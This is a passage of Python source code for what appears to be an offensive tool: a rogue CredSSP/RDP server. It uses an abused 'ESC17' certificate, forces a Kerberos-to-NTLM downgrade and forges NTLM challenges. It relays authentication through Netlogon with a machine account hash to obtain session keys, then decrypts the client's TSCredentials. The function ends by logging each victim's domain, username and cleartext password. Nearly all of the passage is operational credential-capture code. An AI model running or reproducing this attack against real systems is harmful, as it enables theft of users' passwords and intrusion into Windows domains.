        log.warning("[T1][NRPC] SamLogonWithFlags sealed failed (%s) -> fallback "
                    "SamLogonEx sealed (without authenticator)", e)
        validation = _samlogon_ex_fallback(nrpc, rpc, computer, domain, username,
                                           workstation, server_challenge, nt_response,
                                           lm_response)
    if validation is None:
        raise RuntimeError("Netlogon SamLogon: no validation obtained")

    # UserSessionKey in cleartext (the RPC SSP unsealed the stub). NTLM ExportedSessionKey:
    usk = _key_bytes(validation["UserSessionKey"])
    log.info("[T1][NRPC] UserSessionKey (SessionBaseKey, cleartext) = %s", usk.hex())
    if usk == b"\x00" * 16:
        log.warning("[T1][NRPC] UserSessionKey null: invalid creds OR wrong "
                    "serverChallenge/NtResponse (verify the alignment).")
    exported = derive_session_key(usk, enc_random_session_key, ntlm_flags)
    return exported


def _key_bytes(struct_key):
    """Extracts 16 bytes from an impacket key field (USER_SESSION_KEY / CYPHER_BLOCK[])."""
    try:
        return b"".join(bytes(b["Data"]) for b in struct_key["data"])
    except Exception:
        try:
            return bytes(struct_key)
        except Exception:
            return struct_key.getData()[:16]


# --------------------------------------------------------------------------- #
# Orchestration: server-side CredSSP dialogue over the TLS socket
# --------------------------------------------------------------------------- #
def _recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf


def _recv_der(sock):
    """Reads a complete DER TLV (SEQUENCE 0x30) from the TLS socket."""
    hdr = _recv_exact(sock, 2)
    if not hdr or hdr[0] != 0x30:
        return None
    b = hdr[1]
    if b < 0x80:
        length, lenbytes = b, b""
    else:
        n = b & 0x7F
        lenbytes = _recv_exact(sock, n)
        if lenbytes is None:
            return None
        length = int.from_bytes(lenbytes, "big")
    body = _recv_exact(sock, length)
    if body is None:
        return None
    return hdr + lenbytes + body


def _extract_ntlm(token, peer, phase):
    """Unwraps a negoToken: returns (ntlm_bytes|None, spnego_ctx) where spnego_ctx
    contains, depending on the type: {spnego, kind, mech_oids, mechlist_der} (negTokenInit) or
    {spnego, kind, mechlist_mic, neg_state} (negTokenResp).
    Detects SPNEGO vs raw NTLM and logs head hex / negState / mechListMIC (lab debug)."""
    log.info("[T1] %s : negoToken %s (%d B) head=%s", peer, phase, len(token or b""),
             (token[:16].hex() if token else "-"))
    if not is_spnego(token):
        return token, {"spnego": False, "kind": "raw"}       # raw NTLM (rare)
    ctx = {"spnego": True}
    if token[0] in (0x60, 0xA0):                             # negTokenInit
        ntlm_tok, mech_oids, mechlist_der = parse_nego_init(token)
        ctx.update(kind="init", mech_oids=mech_oids, mechlist_der=mechlist_der)
        log.info("[T1] %s : SPNEGO negTokenInit mechTypes=%s mechToken=%s",
                 peer, [_mech_name(o) for o in mech_oids],
                 (ntlm_tok[:8].hex() if ntlm_tok else "ABSENT"))
        return ntlm_tok, ctx
    # negTokenResp (0xA1)
    ntlm_tok, mic, neg_state = parse_nego_resp(token)
    ctx.update(kind="resp", mechlist_mic=mic, neg_state=neg_state)
    log.info("[T1] %s : SPNEGO negTokenResp negState=%s responseToken=%s mechListMIC=%s",
             peer, neg_state, (ntlm_tok[:8].hex() if ntlm_tok else "ABSENT"),
             mic.hex() if mic else "ABSENT")
    return ntlm_tok, ctx


def _mech_name(oid):
    if oid == NTLM_OID:
        return "NTLM"
    if oid in KRB5_OIDS:
        return "Kerberos"
    return oid.hex()


def run_credssp_server(tls_cli, cert_pem, netlogon_cfg, peer):
    """Runs the CredSSP server role (SPNEGO/NTLM) over the TLS socket already established
    with the ESC17 cert.

    cert_pem      : PEM of the ESC17 cert (to extract the binding public key).
    netlogon_cfg  : dict {machine_account, machine_nthash, dc_ip, dc_name, domain}.
    """
    pubkey = server_public_key(cert_pem)
    log.info("[T1] %s : PublicKey (PKCS#1 DER) %d bytes -> %s...", peer, len(pubkey),
             pubkey[:8].hex())

    # --- 1) TSRequest #1 : negTokenInit{ mechTypes, optimistic mechToken } --- #
    raw = _recv_der(tls_cli)
    if raw is None:
        log.warning("[T1] %s : no TSRequest #1", peer)
        return
    ts1 = _parse_ts_request(raw)
    if not ts1["nego_tokens"]:
        log.warning("[T1] %s : TSRequest #1 without negoToken", peer)
        return
    opt_token, spnego1 = _extract_ntlm(ts1["nego_tokens"][0], peer, "#1 (Init)")
    spnego = spnego1.get("spnego", False)                     # SPNEGO or raw NTLM?
    mech_oids = spnego1.get("mech_oids", [])
    # mechListMIC: signed over the EXACT DER of the original MechTypeList (the 4 OIDs received).
    mechlist_der = spnego1.get("mechlist_der")

    # NTLM must appear in mechTypes, otherwise we cannot forge anything.
    if spnego and NTLM_OID not in mech_oids:
        log.warning("[T1] %s : negTokenInit without NTLM (mechTypes=%s) -> Kerberos-only, "
                    "T1 NOT APPLICABLE, clean abort", peer,
                    [_mech_name(o) for o in mech_oids])
        return
    log.info("[T1] %s : CredSSP v=%s SPNEGO=%s mechTypes=%s", peer, ts1["version"], spnego,
             [_mech_name(o) for o in mech_oids])

    # Downgrade required when the optimistic mechToken is NOT NTLM (typically a
    # Kerberos AP-REQ, since Kerberos is the preferred mech). RFC 4178: if the selected
    # mech (NTLM) != preferred mech (Kerberos) -> mechListMIC MANDATORY on both sides.
    optimistic_ntlm = bool(opt_token and opt_token.startswith(b"NTLMSSP\x00"))
    downgraded = spnego and not optimistic_ntlm
    mic_required = downgraded                                 # MIC mandatory after downgrade

    type1 = None
    if optimistic_ntlm:
        type1 = opt_token
        log.info("[T1] %s : optimistic mechToken = NTLM Type1 (no downgrade required)", peer)
    elif spnego:
        # --- 1b) NTLM SELECTION: negTokenResp{accept-incomplete, supportedMech=NTLM} --
        sel = build_nego_resp_select()
        log.info("[T1] %s : optimistic mechToken NON-NTLM (head=%s) -> SPNEGO downgrade "
                 "Kerberos->NTLM ; negTokenResp SELECTION (request-mic) = %s", peer,
                 (opt_token[:8].hex() if opt_token else "-"), sel.hex())
        tls_cli.sendall(_ts_request(nego_token=sel))
        raw = _recv_der(tls_cli)
        if raw is None:
            log.warning("[T1] %s : client refuses the Kerberos->NTLM downgrade (no "
                        "response ; NTLM probably disabled) -> WALL", peer)
            return
        tsx = _parse_ts_request(raw)
        if not tsx["nego_tokens"]:
            log.warning("[T1] %s : selection response without negoToken (raw TSRequest=%s) "
                        "-> abort", peer, raw[:32].hex())
            return
        type1, sx = _extract_ntlm(tsx["nego_tokens"][0], peer, "#1b (select->Type1)")
        if sx.get("neg_state") == 2:                          # reject
            log.warning("[T1] %s : client REJECTS the Kerberos->NTLM downgrade "
                        "(negState=reject ; NTLM disabled on client side) -> WALL", peer)
            return
        if not type1 or not type1.startswith(b"NTLMSSP\x00"):
            log.warning("[T1] %s : client refuses the Kerberos->NTLM downgrade (no "
                        "Type1 after selection, head=%s ; NTLM disabled) -> WALL", peer,
                        (type1[:8].hex() if type1 else "-"))
            return
    else:
        type1 = opt_token                                    # raw NTLM outside SPNEGO
    if not type1 or not type1.startswith(b"NTLMSSP\x00"):
        log.warning("[T1] %s : no usable NTLM Type1 -> abort", peer)
        return
    log.info("[T1] %s : Type1 (NEGOTIATE) obtained (%d B, downgrade=%s, MIC_required=%s)",
             peer, len(type1), downgraded, mic_required)

    # --- 2) TSRequest : negTokenResp{ accept-incomplete [, NTLM], Type2 } --- #
    server_challenge = os.urandom(8)
    domain = netlogon_cfg["domain"]
    nb_domain = domain.split(".")[0].upper()
    computer = (netlogon_cfg.get("machine_account") or "SERVER$").rstrip("$")
    type2, _srv_flags = build_type2(server_challenge, nb_domain, computer,
                                    dns_domain=domain)
    # After an explicit selection, supportedMech can be omitted (already negotiated).
    nego_out = (build_nego_resp_challenge(type2, with_supported_mech=not downgraded)
                if spnego else type2)
    tls_cli.sendall(_ts_request(nego_token=nego_out))
    log.info("[T1] %s : Type2 (CHALLENGE) sent%s, serverChallenge=%s", peer,
             (" [negTokenResp accept-incomplete, supportedMech=%s]"
              % ("none" if downgraded else "NTLM")) if spnego else "",
             server_challenge.hex())
    if spnego:
        log.info("[T1] %s : negTokenResp(Type2) bytes = %s", peer, nego_out.hex())

    # --- 3) Next TSRequest : negTokenResp{ Type3 [, mechListMIC] } + pubKeyAuth #
    raw = _recv_der(tls_cli)
    if raw is None:
        log.warning("[T1] %s : no Type3 - the client rejected our CHALLENGE and "
                    "falls back to SSL-only (SPNEGO/flags/downgrade ?)", peer)
        return
    ts2 = _parse_ts_request(raw)
    if not ts2["nego_tokens"]:
        # dump everything the client returns (possible error/reject negTokenResp)
        log.warning("[T1] %s : TSRequest without usable negoToken ; raw=%s "
                    "(errorCode=%s)", peer, raw[:48].hex(), ts2.get("error_code"))
        return
    type3, spnego2 = _extract_ntlm(ts2["nego_tokens"][0], peer, "#3 (Auth)")
    client_mic = spnego2.get("mechlist_mic")
    client_nonce = ts2["client_nonce"]
    client_pubkeyauth = ts2["pub_key_auth"]
    if not type3 or not type3.startswith(b"NTLMSSP\x00"):
        log.warning("[T1] %s : responseToken is not an NTLM Type3 -> abort", peer)
        return
    if mic_required and client_mic is None:
        log.warning("[T1] %s : downgrade active but the client does NOT send a mechListMIC "
                    "(RFC 4178 requires it after a non-preferred selection) - we continue but "
                    "the client will probably reject (to validate in the lab)", peer)
    t3 = parse_type3(type3)
    flags = t3["flags"]
    log.info("[T1] %s : Type3 (AUTHENTICATE) received : %s\\%s wks=%s flags=0x%08X "
             "KEY_EXCH=%d clientNonce=%s mechListMIC=%s", peer, t3["domain"], t3["user"],
             t3["workstation"], flags, bool(flags & NTLMSSP_NEGOTIATE_KEY_EXCH),
             client_nonce.hex() if client_nonce else "ABSENT",
             "yes" if client_mic else "no")

    # --- 4+5) Netlogon pass-through -> client's NTLM ExportedSessionKey ----- #
    # The pass-through already does the NTLMv2 derivation (KeyExchangeKey=UserSessionKey then
    # RC4K if KEY_EXCH), like smbserver, and returns the ExportedSessionKey directly.
    exported = netlogon_session_base_key(
        netlogon_cfg, t3["domain"] or nb_domain, t3["user"], t3["workstation"],
        server_challenge, t3["nt_response"], t3["lm_response"],
        t3["enc_random_session_key"], flags)
    log.info("[T1] %s : ExportedSessionKey = %s", peer, exported.hex())
    keys = _make_keys(exported, flags)

    # Per-direction sequence counters (continuous RC4/GSS stream, cf. [MS-NLMP]).
    client_seq = 0
    server_seq = 0

    # --- 6) incoming mechListMIC (SPNEGO): verify ------------------------- #
    # Client stream: mechListMIC=seq0, then pubKeyAuth=seq1, then authInfo=seq2.
    # If no mechListMIC (direct NTLM/IP path), pubKeyAuth=seq0, authInfo=seq1.
    if spnego and client_mic is not None and mechlist_der is not None:
        mic_ok = gss_verify_mic(flags, keys["client_sign"], keys["client_handle"],
                                mechlist_der, client_mic, client_seq)
        log.info("[T1] %s : client mechListMIC (seq %d) MAC_ok=%s", peer, client_seq, mic_ok)
        if not mic_ok:
            log.warning("[T1] %s : client mechListMIC invalid -> verify mechTypes DER / "
                        "seqnum order (see lab points)", peer)
        client_seq += 1

    # --- 6b) DOWNGRADE path: complete SPNEGO first, pubKeyAuth afterwards - #
    # On the downgrade (mandatory mechListMIC), there is ONE MORE ROUND: the Type3 arrives
    # WITHOUT pubKeyAuth/clientNonce (SPNEGO not yet finished on the client side). We complete
    # SPNEGO (accept-completed + server mechListMIC ONLY, no pubKeyAuth), THEN the client sends
    # its pubKeyAuth+clientNonce in a separate TSRequest.
    if mic_required and client_pubkeyauth is None:
        if mechlist_der is None:
            log.warning("[T1] %s : downgrade without mechlist_der -> unable to sign the "
                        "server mechListMIC", peer)
            return
        server_mic = gss_get_mic(flags, keys["server_sign"], keys["server_handle"],
                                 mechlist_der, server_seq)   # server mechListMIC seq0
        nego_final = build_nego_resp_final(mechlist_mic=server_mic)
        server_seq += 1
        tls_cli.sendall(_ts_request(nego_token=nego_final))  # WITHOUT pubKeyAuth
        log.info("[T1] %s : SPNEGO completed (negTokenResp accept-completed + server "
                 "mechListMIC seq %d), waiting for the client pubKeyAuth", peer, server_seq - 1)

        raw = _recv_der(tls_cli)
        if raw is None:
            log.warning("[T1] %s : no pubKeyAuth TSRequest after SPNEGO completion "
                        "(did the client reject our server mechListMIC?)", peer)
            return
        tsp = _parse_ts_request(raw)
        client_pubkeyauth = tsp["pub_key_auth"]
        client_nonce = tsp["client_nonce"]
        log.info("[T1] %s : pubKeyAuth TSRequest received (pubKeyAuth=%s clientNonce=%s)", peer,
                 "yes" if client_pubkeyauth else "no",
                 client_nonce.hex() if client_nonce else "ABSENT")
        if client_pubkeyauth is None:
            log.warning("[T1] %s : post-SPNEGO TSRequest without pubKeyAuth -> abort", peer)
            return

        # CRUCIAL (aligned with the lab): once SPNEGO is completed, CredSSP restarts a
        # FRESH RC4 keystream for pubKeyAuth/authInfo (proven: binding_match=True after
        # RC4-decrypt on a fresh handle). BUT the seqnum counter is NOT reset to
        # zero: the mechListMIC consumed seq 0, so pubKeyAuth = seq 1, authInfo =
        # seq 2. (The seq is part of the checksum HMAC, not the keystream: that is
        # why the message decrypted fine but the MAC failed with seq=0.)
        # We therefore keep client_seq/server_seq unchanged (= 1 here).
        keys = _make_keys(exported, flags)                   # fresh RC4 handles (seqs kept)
        log.info("[T1] %s : CredSSP - RC4 keystream reset (fresh handles), seqs kept "
                 "(pubKeyAuth expected seq %d)", peer, client_seq)

    # --- 7) Verify the client pubKeyAuth + server response ------------- #
    if client_nonce is None:
        # LEGACY version (pre CVE-2018-0886): pubKeyAuth = Enc(PublicKey), response
        # = Enc(PublicKey with the 1st byte incremented). Patched has priority; fallback here.
        log.warning("[T1] %s : no clientNonce -> trying LEGACY pubKeyAuth mode", peer)
        if client_pubkeyauth is not None:
            recv, ok = gss_unwrap(flags, keys["client_sign"], keys["client_handle"],
                                  client_pubkeyauth, client_seq)
            log.info("[T1] %s : client pubKeyAuth (legacy, seq %d) MAC_ok=%s, ==pubkey:%s",
                     peer, client_seq, ok, recv == pubkey)
        resp_key = bytearray(pubkey)
        resp_key[0] = (resp_key[0] + 1) & 0xFF
        server_pka = gss_wrap(flags, keys["server_sign"], keys["server_handle"],
                              bytes(resp_key), server_seq)
    else:
        # PATCHED version: binding hash SHA256(magic + clientNonce + PublicKey).
        expected = hashlib.sha256(CLIENT_TO_SERVER + client_nonce + pubkey).digest()
        # DERIVE the pubKeyAuth seq (do not guess): we know the expected plaintext,
        # we look for the seq whose HMAC validates the checksum. We test the current client_seq
        # (=1 on downgrade, =0 direct) then 0/1/2 as fallback. Since the keystream was already
        # reset (binding_match=True), only the HMAC seqnum was left to align.
        candidates = [client_seq] + [s for s in (0, 1, 2) if s != client_seq]
        if client_pubkeyauth is not None:
            recv, won_seq, ok = gss_unwrap_derive_seq(
                flags, keys["client_sign"], keys["client_handle"],
                client_pubkeyauth, candidates)
            log.info("[T1] %s : client pubKeyAuth MAC_ok=%s (winning seq=%s, tested=%s), "
                     "binding_match=%s", peer, ok, won_seq, candidates, recv == expected)
            if won_seq is not None and won_seq != client_seq:
                log.info("[T1] %s : pubKeyAuth seq adjusted %d -> %d (align the counter)",
                         peer, client_seq, won_seq)
                client_seq = won_seq
                server_seq = won_seq                         # same seq on server side (symmetry)
            if recv != expected:
                log.warning("[T1] %s : client binding hash != expected -> verify the "
                            "PublicKey format (PKCS#1 vs SPKI) or clientNonce", peer)
        server_hash = hashlib.sha256(SERVER_TO_CLIENT + client_nonce + pubkey).digest()
        server_pka = gss_wrap(flags, keys["server_sign"], keys["server_handle"],
                              server_hash, server_seq)        # server pubKeyAuth = same seq
    client_seq += 1
    server_seq += 1

    # RETURN mechListMIC attached to the pubKeyAuth: ONLY on the NON-downgrade path where
    # the client sends a mechListMIC together with the Type3+pubKeyAuth (rare). On the
    # downgrade, the server mechListMIC was already sent at step 6b (separate round).
    nego_final = None
    if not mic_required and spnego and mechlist_der is not None and client_mic is not None:
        server_mic = gss_get_mic(flags, keys["server_sign"], keys["server_handle"],
                                 mechlist_der, server_seq)
        nego_final = build_nego_resp_final(mechlist_mic=server_mic)
        server_seq += 1
        log.info("[T1] %s : server mechListMIC (seq %d) attached to the pubKeyAuth",
                 peer, server_seq - 1)

    tls_cli.sendall(_ts_request(nego_token=nego_final, pub_key_auth=server_pka))
    log.info("[T1] %s : server pubKeyAuth sent (seq %d, %d B)%s", peer, server_seq - 1,
             len(server_pka), " + negTokenResp accept-completed" if nego_final else "")

    # --- 8) TSRequest #3 : authInfo (encrypted TSCredentials) ----------------- #
    raw = _recv_der(tls_cli)
    if raw is None:
        log.warning("[T1] %s : no TSRequest #3 (authInfo) - the client may have "
                    "rejected our pubKeyAuth (review crypto/binding/MIC)", peer)
        return
    ts3 = _parse_ts_request(raw)
    if ts3["auth_info"] is None:
        log.warning("[T1] %s : TSRequest #3 without authInfo", peer)
        return
    # authInfo = next client message -> current client_seq (the client RC4 stream has already
    # consumed [mechListMIC?] then pubKeyAuth, hence the alignment).
    ts_creds, mac_ok = gss_unwrap(flags, keys["client_sign"], keys["client_handle"],
                                  ts3["auth_info"], client_seq)
    log.info("[T1] %s : authInfo received and unsealed (seq %d, MAC_ok=%s, %d B)",
             peer, client_seq, mac_ok, len(ts_creds))
    parsed = _parse_ts_credentials(ts_creds)
    if parsed is None:
        log.warning("[T1] %s : TSCredentials parsing failed", peer)
        return
    dom, usr, pwd = parsed
    log.info("[T1] %s : credentials decrypted successfully", peer)
    cred.info("  >>> [RDP-CREDSSP] %s\\%s : %s   (host=%s)", dom, usr, pwd, peer)
    return True                                              # success -> option A (capture-once)
